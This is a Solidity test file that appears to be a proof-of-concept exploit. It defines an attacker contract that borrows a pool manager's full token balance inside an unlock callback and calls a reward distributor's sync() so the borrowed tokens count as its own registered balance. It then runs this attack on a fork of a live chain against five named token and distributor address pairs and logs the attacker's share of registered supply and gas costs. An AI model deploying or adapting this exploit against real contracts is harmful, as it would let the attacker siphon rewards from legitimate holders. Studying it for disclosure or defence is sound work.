// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;
interface VmX { function createSelectFork(string calldata) external returns (uint256); function envString(string calldata) external returns (string memory); function envUint(string calldata) external returns (uint256); }
interface IERC20X { function balanceOf(address) external view returns (uint256); function transfer(address,uint256) external returns (bool); }
interface IPMX { function unlock(bytes calldata) external returns (bytes memory); function take(address,address,uint256) external; function sync(address) external; function settle() external returns (uint256); }
interface IDistX { function sync() external; function harvest(uint256) external returns (uint256); function registeredBalance(address) external view returns (uint256); function totalRegisteredSupply() external view returns (uint256); function lastAccountedBalance() external view returns (uint256); function claimable(address) external view returns (uint256); }
contract SnapAttackerX {
    IPMX public immutable pm; IERC20X public immutable token; IDistX public immutable dist;
    constructor(IPMX _pm, IERC20X _t, IDistX _d){pm=_pm;token=_t;dist=_d;}
    receive() external payable {}
    function attack(uint256 amount) external returns (uint256 reg){ pm.unlock(abi.encode(amount)); reg=dist.registeredBalance(address(this)); }
    function unlockCallback(bytes calldata data) external returns (bytes memory){
        require(msg.sender==address(pm),"not pm"); uint256 amount=abi.decode(data,(uint256));
        pm.take(address(token),address(this),amount); dist.sync();
        pm.sync(address(token)); require(token.transfer(address(pm),amount),"repay"); pm.settle();
        return abi.encode(amount);
    }
}
contract ExtendedTest {
    VmX constant vm = VmX(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant PM=0x8366a39CC670B4001A1121B8F6A443A643e40951;
    address constant GTI=0xd3675170B3C1517c97c6Cea21d82bFf524181d9a; address constant GTI_D=0x7aa29c73b44ef3D3f794a9EcD3fe726f2A603468;
    address constant CARDIP=0x0D2CbEF988Cee1BD5EE6D3e87A04651467181136; address constant CARDIP_D=0x185598B2983772B0F5e677903657AD2efa2D525a;
    address constant GRINCH=0x2e5eEf1B1Cb78CC2c29A1b92586719b5AD00D7E4; address constant GRINCH_D=0x3DdBC1E07875Bf831a2e087963b8E48cA979eC92;
    address constant FREEZE=0x8289756d47bfAd8DFf14A56072b6DEea3A3EAC75; address constant FREEZE_D=0xA6722C7d9a23adB8c98A9D17d24D2f4faF8A8877;
    address constant V1=0xAd360a9D3958887A6d235b8086E7152c5ec36Ad8; address constant V1_D=0x492eada6eD8Bc252c30258018174eAD55E0a189C;
    function _log(string memory s,uint256 v) internal { (bool ok,)=address(0x000000000000000000636F6e736F6c652e6c6f67).call(abi.encodeWithSignature("log(string,uint256)",s,v)); ok; }
    function setUp() public {
        string memory rpc="https://rpc.mainnet.chain.robinhood.com";
        try vm.envString("RH_RPC") returns (string memory e){ if(bytes(e).length>0) rpc=e; } catch {}
        vm.createSelectFork(rpc);
    }
    function _reg(string memory label,address tok,address dist) internal returns (uint256 used) {
        IERC20X t=IERC20X(tok); IDistX d=IDistX(dist); IPMX pm=IPMX(PM);
        uint256 bal=t.balanceOf(PM);
        uint256 beforeReg=d.totalRegisteredSupply();
        uint256 g0=gasleft();
        SnapAttackerX a=new SnapAttackerX(pm,t,d);
        uint256 deployGas=g0-gasleft();
        uint256 g1=gasleft();
        uint256 reg=a.attack(bal);
        uint256 attackGas=g1-gasleft();
        uint256 afterReg=d.totalRegisteredSupply();
        _log(string.concat(label," pmBal"),bal);
        _log(string.concat(label," reg"),reg);
        _log(string.concat(label," totalRegBefore"),beforeReg);
        _log(string.concat(label," totalRegAfter"),afterReg);
        if(afterReg>0) _log(string.concat(label," shareBps"),reg*10000/afterReg);
        _log(string.concat(label," attackerTokAfter"),t.balanceOf(address(a)));
        _log(string.concat(label," deployGas"),deployGas);
        _log(string.concat(label," attackGas"),attackGas);
        // harvest immediately with no pending fee token balance: must return 0
        uint256 h=d.harvest(0);
        _log(string.concat(label," harvestNowWei"),h);
        _log(string.concat(label," lastAccounted"),d.lastAccountedBalance());
        used=deployGas+attackGas;
    }
    function test_extended_live_state_all_old_distributors() public {
        _log("block.timestamp",block.timestamp);
        _log("block.number(Arb L1?)",block.number);
        // negative control: plain sync with zero balance registers nothing
        IDistX cd=IDistX(CARDIP_D);
        uint256 beforeTot=cd.totalRegisteredSupply();
        cd.sync();
        _log("NEG plain_sync_zero_registered",cd.registeredBalance(address(this)));
        _log("NEG totalReg unchanged delta",cd.totalRegisteredSupply()-beforeTot);
        _log("NEG claimable",cd.claimable(address(this)));
        _reg("CARDIP",CARDIP,CARDIP_D);
        _reg("GTI",GTI,GTI_D);
        _reg("GRINCH",GRINCH,GRINCH_D);
        _reg("FREEZE",FREEZE,FREEZE_D);
        _reg("V1",V1,V1_D);
    }
}
